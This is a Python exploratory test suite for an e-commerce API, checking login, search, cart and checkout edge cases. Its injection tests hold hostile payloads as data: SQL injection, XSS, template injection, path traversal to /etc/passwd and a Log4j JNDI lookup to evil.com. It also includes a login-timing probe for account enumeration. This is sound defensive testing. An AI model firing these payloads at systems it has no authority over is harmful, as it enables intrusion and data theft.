#!/usr/bin/env python3
"""
E-commerce Platform Exploratory Test Suite
================================================================================
Comprehensive exploratory testing for edge cases, usability, and manual scenarios.

Test Coverage:
- Edge case discovery and boundary testing
- Usability testing and user experience validation
- Error handling and recovery scenarios
- Manual testing scenarios with guided exploration
- Negative testing and unexpected input validation

Generated from JIRA stories using MCP database tools.
Original source: sample_jira_data.json
"""

import os
import sys
import json
import time
import subprocess
import logging
import traceback
import random
import string
from datetime import datetime, timedelta
from typing import Dict, List, Any, Optional, Tuple
from dataclasses import dataclass

# Testing imports
import pytest
import requests
from faker import Faker

# Configuration import
from test_config import config, test_data_generator, enhanced_assert_with_logging

# Initialize logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler(f'exploratory_test_execution_{datetime.now().strftime("%Y%m%d_%H%M%S")}.log'),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger(__name__)

@dataclass
class ExploratoryTestMetrics:
    """Metrics for exploratory testing discoveries and insights"""
    edge_cases_discovered: List[str]
    usability_issues_found: List[str]
    error_scenarios_tested: List[str]
    boundary_conditions_tested: List[str]
    unexpected_behaviors: List[str]
    manual_test_scenarios: List[str]
    
    def __post_init__(self):
        if not self.edge_cases_discovered:
            self.edge_cases_discovered = []
        if not self.usability_issues_found:
            self.usability_issues_found = []
        if not self.error_scenarios_tested:
            self.error_scenarios_tested = []
        if not self.boundary_conditions_tested:
            self.boundary_conditions_tested = []
        if not self.unexpected_behaviors:
            self.unexpected_behaviors = []
        if not self.manual_test_scenarios:
            self.manual_test_scenarios = []
    
    def add_edge_case(self, case: str):
        """Record discovered edge case"""
        self.edge_cases_discovered.append(case)
        logger.info(f"🔍 Edge case discovered: {case}")
    
    def add_usability_issue(self, issue: str):
        """Record usability issue"""
        self.usability_issues_found.append(issue)
        logger.warning(f"🎨 Usability issue: {issue}")
    
    def add_unexpected_behavior(self, behavior: str):
        """Record unexpected system behavior"""
        self.unexpected_behaviors.append(behavior)
        logger.warning(f"❓ Unexpected behavior: {behavior}")
    
    def get_discovery_summary(self) -> Dict[str, int]:
        """Get summary of exploratory discoveries"""
        return {
            'edge_cases': len(self.edge_cases_discovered),
            'usability_issues': len(self.usability_issues_found),
            'error_scenarios': len(self.error_scenarios_tested),
            'boundary_conditions': len(self.boundary_conditions_tested),
            'unexpected_behaviors': len(self.unexpected_behaviors),
            'manual_scenarios': len(self.manual_test_scenarios)
        }

class ExploratoryTestBase:
    """Base class for exploratory testing with discovery tracking"""
    
    def __init__(self):
        self.metrics = ExploratoryTestMetrics()
        self.session = requests.Session()
        self.session.timeout = config.test_timeout
        self.fake = Faker()
        self.test_start_time = None
    
    def discover_edge_case(self, case_description: str, test_function, *args, **kwargs):
        """Execute a test function and track edge case discovery"""
        logger.info(f"🔍 Exploring edge case: {case_description}")
        
        try:
            result = test_function(*args, **kwargs)
            self.metrics.add_edge_case(f"{case_description} - Handled correctly")
            return result
        except Exception as e:
            self.metrics.add_edge_case(f"{case_description} - Error: {str(e)}")
            logger.error(f"Edge case revealed issue: {e}")
            return None
    
    def test_boundary_condition(self, description: str, value, expected_behavior: str):
        """Test boundary conditions with various input values"""
        logger.info(f"🎯 Testing boundary condition: {description} with value: {value}")
        
        self.metrics.boundary_conditions_tested.append(f"{description}: {value}")
        
        # This would be implemented by subclasses with specific API calls
        logger.info(f"Expected behavior: {expected_behavior}")
    
    def explore_error_handling(self, scenario: str, error_trigger_function, *args, **kwargs):
        """Explore error handling scenarios"""
        logger.info(f"💥 Testing error scenario: {scenario}")
        
        try:
            result = error_trigger_function(*args, **kwargs)
            self.metrics.add_unexpected_behavior(f"Expected error but got success in: {scenario}")
            return result
        except Exception as e:
            self.metrics.error_scenarios_tested.append(f"{scenario}: {str(e)}")
            logger.info(f"✅ Error handled as expected: {e}")
            return None
    
    def generate_random_boundary_values(self, data_type: str) -> List[Any]:
        """Generate random boundary values for testing"""
        if data_type == "string":
            return [
                "",  # Empty string
                "a",  # Single character
                "a" * 255,  # Long string
                "a" * 1000,  # Very long string
                "🚀" * 100,  # Unicode characters
                "SELECT * FROM users",  # SQL injection attempt
                "<script>alert('xss')</script>",  # XSS attempt
                "\0\n\r\t",  # Control characters
            ]
        elif data_type == "integer":
            return [
                0, 1, -1,
                2147483647,  # Max 32-bit int
                -2147483648,  # Min 32-bit int
                999999999999999,  # Very large number
                0.5,  # Float in int field
            ]
        elif data_type == "email":
            return [
                "",  # Empty
                "invalid",  # No @ symbol
                "@domain.com",  # Missing username
                "user@",  # Missing domain
                "user@domain",  # Missing TLD
                "user@domain.c",  # Short TLD
                "user@" + "a" * 255 + ".com",  # Long domain
                "user+tag@domain.com",  # Plus addressing
                "user@domain.co.uk",  # Multi-part TLD
            ]
        else:
            return []

class TestExploratoryUserStory001Authentication(ExploratoryTestBase):
    """Exploratory tests for authentication edge cases and usability"""
    
    def test_explore_auth_001_extreme_inputs(self):
        """Explore authentication with extreme and boundary inputs"""
        logger.info("🧪 Starting Exploratory Auth Test: Extreme Inputs")
        
        # Test extreme username/email lengths
        auth_url = f"{config.api_url}/auth/login"
        
        extreme_emails = self.generate_random_boundary_values("email")
        extreme_passwords = self.generate_random_boundary_values("string")
        
        for email in extreme_emails[:5]:  # Test first 5 to avoid excessive requests
            for password in extreme_passwords[:3]:  # Test first 3 passwords per email
                
                self.discover_edge_case(
                    f"Login with email: '{email[:50]}...' and password length: {len(password)}",
                    self._attempt_login,
                    email, password
                )
                
                time.sleep(0.5)  # Rate limiting
    
    def test_explore_auth_002_timing_attacks(self):
        """Explore potential timing attack vulnerabilities"""
        logger.info("🧪 Starting Exploratory Auth Test: Timing Attacks")
        
        auth_url = f"{config.api_url}/auth/login"
        
        # Test with valid vs invalid usernames
        valid_email = "test@example.com"
        invalid_email = "nonexistent@example.com"
        password = "anypassword"
        
        # Measure response times
        valid_times = []
        invalid_times = []
        
        for i in range(5):
            # Test valid username, wrong password
            start_time = time.time()
            self._attempt_login(valid_email, password)
            valid_times.append(time.time() - start_time)
            
            time.sleep(1)
            
            # Test invalid username
            start_time = time.time()
            self._attempt_login(invalid_email, password)
            invalid_times.append(time.time() - start_time)
            
            time.sleep(1)
        
        avg_valid_time = sum(valid_times) / len(valid_times)
        avg_invalid_time = sum(invalid_times) / len(invalid_times)
        
        timing_difference = abs(avg_valid_time - avg_invalid_time)
        
        if timing_difference > 0.1:  # More than 100ms difference
            self.metrics.add_usability_issue(f"Potential timing attack vulnerability: {timing_difference:.3f}s difference")
        
        logger.info(f"Timing analysis - Valid: {avg_valid_time:.3f}s, Invalid: {avg_invalid_time:.3f}s")
    
    def test_explore_auth_003_session_handling(self):
        """Explore session management edge cases"""
        logger.info("🧪 Starting Exploratory Auth Test: Session Handling")
        
        # Test concurrent logins
        self.discover_edge_case(
            "Multiple simultaneous logins",
            self._test_concurrent_logins
        )
        
        # Test session expiration handling
        self.discover_edge_case(
            "Expired session token usage",
            self._test_expired_session
        )
        
        # Test invalid session tokens
        invalid_tokens = [
            "",  # Empty token
            "invalid",  # Simple string
            "a" * 1000,  # Very long token
            "Bearer " + "a" * 500,  # Long bearer token
            "null",  # Null string
            "undefined",  # Undefined string
        ]
        
        for token in invalid_tokens:
            self.discover_edge_case(
                f"Invalid session token: '{token[:20]}...'",
                self._test_with_token,
                token
            )
    
    def _attempt_login(self, email: str, password: str) -> Dict[str, Any]:
        """Attempt login with given credentials"""
        try:
            response = self.session.post(
                f"{config.api_url}/auth/login",
                json={"email": email, "password": password},
                timeout=config.test_timeout
            )
            return {"status_code": response.status_code, "response": response.json()}
        except Exception as e:
            return {"error": str(e)}
    
    def _test_concurrent_logins(self):
        """Test multiple concurrent login attempts"""
        import threading
        
        results = []
        
        def login_thread():
            result = self._attempt_login("test@example.com", "password123")
            results.append(result)
        
        threads = [threading.Thread(target=login_thread) for _ in range(5)]
        
        for thread in threads:
            thread.start()
        
        for thread in threads:
            thread.join()
        
        return results
    
    def _test_expired_session(self):
        """Test behavior with expired session"""
        # This would need actual session token to test properly
        expired_token = "expired_token_simulation"
        return self._test_with_token(expired_token)
    
    def _test_with_token(self, token: str):
        """Test API access with specific token"""
        headers = {"Authorization": f"Bearer {token}"}
        try:
            response = self.session.get(
                f"{config.api_url}/user/profile",
                headers=headers,
                timeout=config.test_timeout
            )
            return {"status_code": response.status_code}
        except Exception as e:
            return {"error": str(e)}

class TestExploratoryUserStory002ProductSearch(ExploratoryTestBase):
    """Exploratory tests for product search and catalog edge cases"""
    
    def test_explore_search_001_special_characters(self):
        """Explore search with special characters and symbols"""
        logger.info("🧪 Starting Exploratory Search Test: Special Characters")
        
        special_queries = [
            "café",  # Accented characters
            "naïve",  # Diacritics
            "🚀",  # Emoji
            "日本語",  # Non-Latin characters
            "ñoño",  # Spanish characters
            "москва",  # Cyrillic
            "♠♣♥♦",  # Symbols
            "®™©",  # Special symbols
            "1+1=2",  # Mathematical expressions
            "<>?:",  # Punctuation
        ]
        
        for query in special_queries:
            self.discover_edge_case(
                f"Search with special characters: '{query}'",
                self._perform_search,
                query
            )
            time.sleep(0.3)
    
    def test_explore_search_002_performance_stress(self):
        """Explore search performance under stress conditions"""
        logger.info("🧪 Starting Exploratory Search Test: Performance Stress")
        
        # Test very long search queries
        long_queries = [
            "a" * 100,  # Very long single word
            " ".join(["word"] * 50),  # Many words
            "search " * 30 + "term",  # Repeated words
        ]
        
        for query in long_queries:
            self.discover_edge_case(
                f"Search with long query (length: {len(query)})",
                self._measure_search_performance,
                query
            )
    
    def test_explore_search_003_injection_attempts(self):
        """Explore search functionality for injection vulnerabilities"""
        logger.info("🧪 Starting Exploratory Search Test: Injection Attempts")
        
        injection_queries = [
            "'; DROP TABLE products; --",  # SQL injection
            "' OR '1'='1",  # SQL injection
            "<script>alert('xss')</script>",  # XSS
            "{{7*7}}",  # Template injection
            "${jndi:ldap://evil.com/a}",  # Log4j injection
            "../../../etc/passwd",  # Path traversal
            "eval(alert('test'))",  # JavaScript injection
        ]
        
        for query in injection_queries:
            self.discover_edge_case(
                f"Search injection test: '{query[:30]}...'",
                self._test_search_injection,
                query
            )
            time.sleep(0.5)
    
    def test_explore_search_004_pagination_edge_cases(self):
        """Explore pagination with extreme values"""
        logger.info("🧪 Starting Exploratory Search Test: Pagination Edge Cases")
        
        pagination_tests = [
            {"page": 0, "limit": 10},  # Zero page
            {"page": -1, "limit": 10},  # Negative page
            {"page": 999999, "limit": 10},  # Very high page
            {"page": 1, "limit": 0},  # Zero limit
            {"page": 1, "limit": -1},  # Negative limit
            {"page": 1, "limit": 10000},  # Very high limit
            {"page": "abc", "limit": 10},  # Invalid page type
            {"page": 1, "limit": "xyz"},  # Invalid limit type
        ]
        
        for params in pagination_tests:
            self.discover_edge_case(
                f"Pagination test: page={params['page']}, limit={params['limit']}",
                self._test_search_pagination,
                params
            )
    
    def _perform_search(self, query: str) -> Dict[str, Any]:
        """Perform search with given query"""
        try:
            response = self.session.get(
                f"{config.api_url}/products/search",
                params={"q": query},
                timeout=config.test_timeout
            )
            return {
                "status_code": response.status_code,
                "query": query,
                "response_size": len(response.content)
            }
        except Exception as e:
            return {"error": str(e), "query": query}
    
    def _measure_search_performance(self, query: str) -> Dict[str, Any]:
        """Measure search performance"""
        start_time = time.time()
        result = self._perform_search(query)
        execution_time = time.time() - start_time
        
        result["execution_time"] = execution_time
        
        if execution_time > 5.0:  # More than 5 seconds
            self.metrics.add_usability_issue(f"Slow search performance: {execution_time:.2f}s for query length {len(query)}")
        
        return result
    
    def _test_search_injection(self, query: str) -> Dict[str, Any]:
        """Test search for injection vulnerabilities"""
        result = self._perform_search(query)
        
        # Check if the response indicates potential vulnerability
        if result.get("status_code") == 500:
            self.metrics.add_unexpected_behavior(f"Search injection may have caused server error: {query[:50]}")
        
        return result
    
    def _test_search_pagination(self, params: Dict) -> Dict[str, Any]:
        """Test search with pagination parameters"""
        try:
            response = self.session.get(
                f"{config.api_url}/products",
                params=params,
                timeout=config.test_timeout
            )
            return {"status_code": response.status_code, "params": params}
        except Exception as e:
            return {"error": str(e), "params": params}

class TestExploratoryUserStory003ShoppingCart(ExploratoryTestBase):
    """Exploratory tests for shopping cart edge cases and concurrency"""
    
    def test_explore_cart_001_concurrent_modifications(self):
        """Explore concurrent cart modifications"""
        logger.info("🧪 Starting Exploratory Cart Test: Concurrent Modifications")
        
        # Test adding same item simultaneously
        self.discover_edge_case(
            "Concurrent cart additions",
            self._test_concurrent_cart_operations
        )
        
        # Test cart limit boundary conditions
        cart_limits = [0, 1, 99, 100, 101, 1000, -1]
        
        for limit in cart_limits:
            self.test_boundary_condition(
                f"Cart quantity limit test",
                limit,
                "Should handle cart quantity limits gracefully"
            )
    
    def test_explore_cart_002_data_persistence(self):
        """Explore cart data persistence edge cases"""
        logger.info("🧪 Starting Exploratory Cart Test: Data Persistence")
        
        # Test cart behavior across sessions
        self.discover_edge_case(
            "Cart persistence across browser sessions",
            self._test_cart_persistence
        )
        
        # Test cart with expired product
        self.discover_edge_case(
            "Cart with expired/unavailable products",
            self._test_cart_with_invalid_products
        )
    
    def test_explore_cart_003_price_manipulation(self):
        """Explore cart for price manipulation vulnerabilities"""
        logger.info("🧪 Starting Exploratory Cart Test: Price Manipulation")
        
        price_manipulation_tests = [
            {"price": -1.00},  # Negative price
            {"price": 0.00},  # Zero price
            {"price": 999999.99},  # Very high price
            {"price": 0.001},  # Sub-cent pricing
            {"price": "invalid"},  # Non-numeric price
            {"price": None},  # Null price
        ]
        
        for test_case in price_manipulation_tests:
            self.discover_edge_case(
                f"Price manipulation test: {test_case['price']}",
                self._test_cart_price_manipulation,
                test_case
            )
    
    def _test_concurrent_cart_operations(self):
        """Test concurrent cart operations"""
        import threading
        
        results = []
        product_id = 1
        
        def add_to_cart():
            try:
                response = self.session.post(
                    f"{config.api_url}/cart/add",
                    json={"product_id": product_id, "quantity": 1},
                    timeout=config.test_timeout
                )
                results.append({"status": response.status_code, "thread": threading.current_thread().name})
            except Exception as e:
                results.append({"error": str(e), "thread": threading.current_thread().name})
        
        threads = [threading.Thread(target=add_to_cart, name=f"cart_thread_{i}") for i in range(3)]
        
        for thread in threads:
            thread.start()
        
        for thread in threads:
            thread.join()
        
        return results
    
    def _test_cart_persistence(self):
        """Test cart persistence scenarios"""
        # This would require actual session management
        logger.info("Testing cart persistence - would require session simulation")
        return {"test": "cart_persistence", "note": "Requires session simulation"}
    
    def _test_cart_with_invalid_products(self):
        """Test cart with invalid product references"""
        invalid_products = [
            {"product_id": -1, "quantity": 1},
            {"product_id": 999999, "quantity": 1},
            {"product_id": "invalid", "quantity": 1},
            {"product_id": None, "quantity": 1},
        ]
        
        results = []
        for product in invalid_products:
            try:
                response = self.session.post(
                    f"{config.api_url}/cart/add",
                    json=product,
                    timeout=config.test_timeout
                )
                results.append({"status": response.status_code, "product": product})
            except Exception as e:
                results.append({"error": str(e), "product": product})
        
        return results
    
    def _test_cart_price_manipulation(self, test_case: Dict):
        """Test cart with manipulated prices"""
        # This would depend on API design - prices might not be user-controllable
        logger.info(f"Testing price manipulation scenario: {test_case}")
        return {"test": "price_manipulation", "case": test_case, "note": "API-dependent test"}

class TestExploratoryUserStory004Checkout(ExploratoryTestBase):
    """Exploratory tests for checkout process edge cases"""
    
    def test_explore_checkout_001_payment_edge_cases(self):
        """Explore payment processing edge cases"""
        logger.info("🧪 Starting Exploratory Checkout Test: Payment Edge Cases")
        
        # Test various payment scenarios
        payment_scenarios = [
            {"amount": 0.01},  # Minimum payment
            {"amount": 999999.99},  # Maximum payment
            {"amount": -1.00},  # Negative amount
            {"card_number": "0000000000000000"},  # Invalid card
            {"card_number": "4111111111111111", "cvv": "000"},  # Valid card, invalid CVV
            {"card_number": "4111111111111111", "expiry": "01/20"},  # Expired card
        ]
        
        for scenario in payment_scenarios:
            self.discover_edge_case(
                f"Payment scenario: {scenario}",
                self._test_payment_scenario,
                scenario
            )
    
    def test_explore_checkout_002_timeout_handling(self):
        """Explore checkout timeout and interruption scenarios"""
        logger.info("🧪 Starting Exploratory Checkout Test: Timeout Handling")
        
        # Test checkout process interruption
        self.discover_edge_case(
            "Checkout process timeout simulation",
            self._test_checkout_timeout
        )
        
        # Test partial form submission
        self.discover_edge_case(
            "Partial checkout form submission",
            self._test_partial_checkout
        )
    
    def test_explore_checkout_003_address_validation(self):
        """Explore address validation edge cases"""
        logger.info("🧪 Starting Exploratory Checkout Test: Address Validation")
        
        address_edge_cases = [
            {"address": ""},  # Empty address
            {"address": "A" * 500},  # Very long address
            {"address": "🏠 Main St"},  # Address with emoji
            {"zip_code": "00000"},  # Invalid zip
            {"zip_code": "99999-9999"},  # Extended zip
            {"country": "XX"},  # Invalid country code
            {"state": "ZZ"},  # Invalid state
        ]
        
        for address_case in address_edge_cases:
            self.discover_edge_case(
                f"Address validation: {address_case}",
                self._test_address_validation,
                address_case
            )
    
    def _test_payment_scenario(self, scenario: Dict) -> Dict[str, Any]:
        """Test specific payment scenario"""
        try:
            # This would integrate with actual payment API
            logger.info(f"Testing payment scenario: {scenario}")
            return {"test": "payment_scenario", "scenario": scenario, "note": "Requires payment gateway integration"}
        except Exception as e:
            return {"error": str(e), "scenario": scenario}
    
    def _test_checkout_timeout(self):
        """Test checkout timeout scenarios"""
        # Simulate long checkout process
        logger.info("Simulating checkout timeout scenario")
        return {"test": "checkout_timeout", "note": "Timeout simulation"}
    
    def _test_partial_checkout(self):
        """Test partial checkout form submission"""
        partial_data = {
            "email": "test@example.com",
            # Missing required fields intentionally
        }
        
        try:
            response = self.session.post(
                f"{config.api_url}/checkout",
                json=partial_data,
                timeout=config.test_timeout
            )
            return {"status_code": response.status_code, "partial_data": partial_data}
        except Exception as e:
            return {"error": str(e), "partial_data": partial_data}
    
    def _test_address_validation(self, address_case: Dict) -> Dict[str, Any]:
        """Test address validation with edge cases"""
        try:
            # This would test actual address validation API
            logger.info(f"Testing address validation: {address_case}")
            return {"test": "address_validation", "case": address_case}
        except Exception as e:
            return {"error": str(e), "case": address_case}

class ExploratoryTestRunner:
    """Test runner for exploratory test execution and discovery reporting"""
    
    def __init__(self):
        self.start_time = datetime.now()
        self.test_results = []
        self.overall_metrics = ExploratoryTestMetrics()
    
    def run_all_exploratory_tests(self, test_types: List[str] = None):
        """Execute all exploratory test classes with discovery tracking"""
        
        logger.info("🔍 Starting Comprehensive Exploratory Test Execution")
        logger.info("=" * 80)
        logger.info(f"⏰ Start Time: {self.start_time}")
        logger.info(f"🎯 API Base URL: {config.api_url}")
        logger.info(f"🧭 Focus: Edge case discovery and usability validation")
        
        test_classes = [
            ("TestExploratoryUserStory001Authentication", TestExploratoryUserStory001Authentication),
            ("TestExploratoryUserStory002ProductSearch", TestExploratoryUserStory002ProductSearch),
            ("TestExploratoryUserStory003ShoppingCart", TestExploratoryUserStory003ShoppingCart),
            ("TestExploratoryUserStory004Checkout", TestExploratoryUserStory004Checkout)
        ]
        
        for class_name, test_class in test_classes:
            if test_types and class_name.lower() not in [t.lower() for t in test_types]:
                continue
                
            logger.info(f"\n🔬 EXECUTING EXPLORATORY TESTS: {class_name}")
            logger.info("=" * 80)
            
            try:
                test_instance = test_class()
                class_start_time = time.time()
                
                # Get all test methods
                test_methods = [method for method in dir(test_instance) if method.startswith('test_')]
                
                for method_name in test_methods:
                    method_start_time = time.time()
                    logger.info(f"🧪 Exploring: {method_name}")
                    
                    try:
                        test_method = getattr(test_instance, method_name)
                        test_method()
                        
                        execution_time = time.time() - method_start_time
                        self.test_results.append({
                            'class': class_name,
                            'method': method_name,
                            'status': 'COMPLETED',
                            'execution_time': execution_time,
                            'discoveries': test_instance.metrics.get_discovery_summary()
                        })
                        
                        # Merge metrics
                        self._merge_metrics(test_instance.metrics)
                        
                        logger.info(f"✅ {method_name} - COMPLETED ({execution_time:.2f}s)")
                        logger.info(f"   Discoveries: {test_instance.metrics.get_discovery_summary()}")
                        
                    except Exception as e:
                        execution_time = time.time() - method_start_time
                        self.test_results.append({
                            'class': class_name,
                            'method': method_name,
                            'status': 'ERROR',
                            'execution_time': execution_time,
                            'error': str(e)
                        })
                        logger.error(f"❌ {method_name} - ERROR ({execution_time:.2f}s): {e}")
                
                class_execution_time = time.time() - class_start_time
                logger.info(f"📊 {class_name} exploration completed in {class_execution_time:.2f}s")
                
            except Exception as e:
                logger.error(f"❌ Failed to initialize {class_name}: {e}")
                logger.error(traceback.format_exc())
        
        self._generate_discovery_report()
    
    def _merge_metrics(self, test_metrics: ExploratoryTestMetrics):
        """Merge test metrics into overall metrics"""
        self.overall_metrics.edge_cases_discovered.extend(test_metrics.edge_cases_discovered)
        self.overall_metrics.usability_issues_found.extend(test_metrics.usability_issues_found)
        self.overall_metrics.error_scenarios_tested.extend(test_metrics.error_scenarios_tested)
        self.overall_metrics.boundary_conditions_tested.extend(test_metrics.boundary_conditions_tested)
        self.overall_metrics.unexpected_behaviors.extend(test_metrics.unexpected_behaviors)
        self.overall_metrics.manual_test_scenarios.extend(test_metrics.manual_test_scenarios)
    
    def _generate_discovery_report(self):
        """Generate comprehensive exploratory testing discovery report"""
        end_time = datetime.now()
        total_execution_time = (end_time - self.start_time).total_seconds()
        
        logger.info("\n🔍 COMPREHENSIVE EXPLORATORY TEST DISCOVERY REPORT")
        logger.info("=" * 80)
        logger.info(f"⏰ Total Exploration Time: {total_execution_time:.1f} seconds ({total_execution_time/60:.1f} minutes)")
        logger.info(f"📊 Total Test Methods Executed: {len(self.test_results)}")
        
        # Discovery summary
        discovery_summary = self.overall_metrics.get_discovery_summary()
        logger.info(f"\n🎯 DISCOVERY SUMMARY:")
        logger.info(f"   🔍 Edge Cases Discovered: {discovery_summary['edge_cases']}")
        logger.info(f"   🎨 Usability Issues Found: {discovery_summary['usability_issues']}")
        logger.info(f"   💥 Error Scenarios Tested: {discovery_summary['error_scenarios']}")
        logger.info(f"   🎯 Boundary Conditions Tested: {discovery_summary['boundary_conditions']}")
        logger.info(f"   ❓ Unexpected Behaviors: {discovery_summary['unexpected_behaviors']}")
        logger.info(f"   📋 Manual Scenarios: {discovery_summary['manual_scenarios']}")
        
        # Detailed findings
        if self.overall_metrics.edge_cases_discovered:
            logger.info(f"\n🔍 EDGE CASES DISCOVERED:")
            for case in self.overall_metrics.edge_cases_discovered:
                logger.info(f"   • {case}")
        
        if self.overall_metrics.usability_issues_found:
            logger.info(f"\n🎨 USABILITY ISSUES FOUND:")
            for issue in self.overall_metrics.usability_issues_found:
                logger.info(f"   • {issue}")
        
        if self.overall_metrics.unexpected_behaviors:
            logger.info(f"\n❓ UNEXPECTED BEHAVIORS:")
            for behavior in self.overall_metrics.unexpected_behaviors:
                logger.info(f"   • {behavior}")
        
        # Recommendations
        self._generate_recommendations()
        
        logger.info(f"\n📁 Exploratory test log saved to: exploratory_test_execution_{self.start_time.strftime('%Y%m%d_%H%M%S')}.log")
        logger.info("=" * 80)
    
    def _generate_recommendations(self):
        """Generate actionable recommendations based on discoveries"""
        logger.info(f"\n💡 RECOMMENDATIONS:")
        
        if len(self.overall_metrics.usability_issues_found) > 5:
            logger.info("   • Consider comprehensive UX review - multiple usability issues discovered")
        
        if len(self.overall_metrics.unexpected_behaviors) > 3:
            logger.info("   • Review error handling and input validation - unexpected behaviors found")
        
        if len(self.overall_metrics.edge_cases_discovered) > 10:
            logger.info("   • Add automated regression tests for discovered edge cases")
        
        logger.info("   • Document discovered edge cases for future testing reference")
        logger.info("   • Consider implementing additional input validation based on findings")
        logger.info("   • Review system behavior under stress conditions")

if __name__ == "__main__":
    # Handle command line arguments
    import sys
    
    test_types = sys.argv[1:] if len(sys.argv) > 1 else None
    
    if test_types:
        logger.info(f"Running specific exploratory test types: {', '.join(test_types)}")
    else:
        logger.info("Running all exploratory tests")
    
    # Run exploratory tests
    runner = ExploratoryTestRunner()
    runner.run_all_exploratory_tests(test_types)
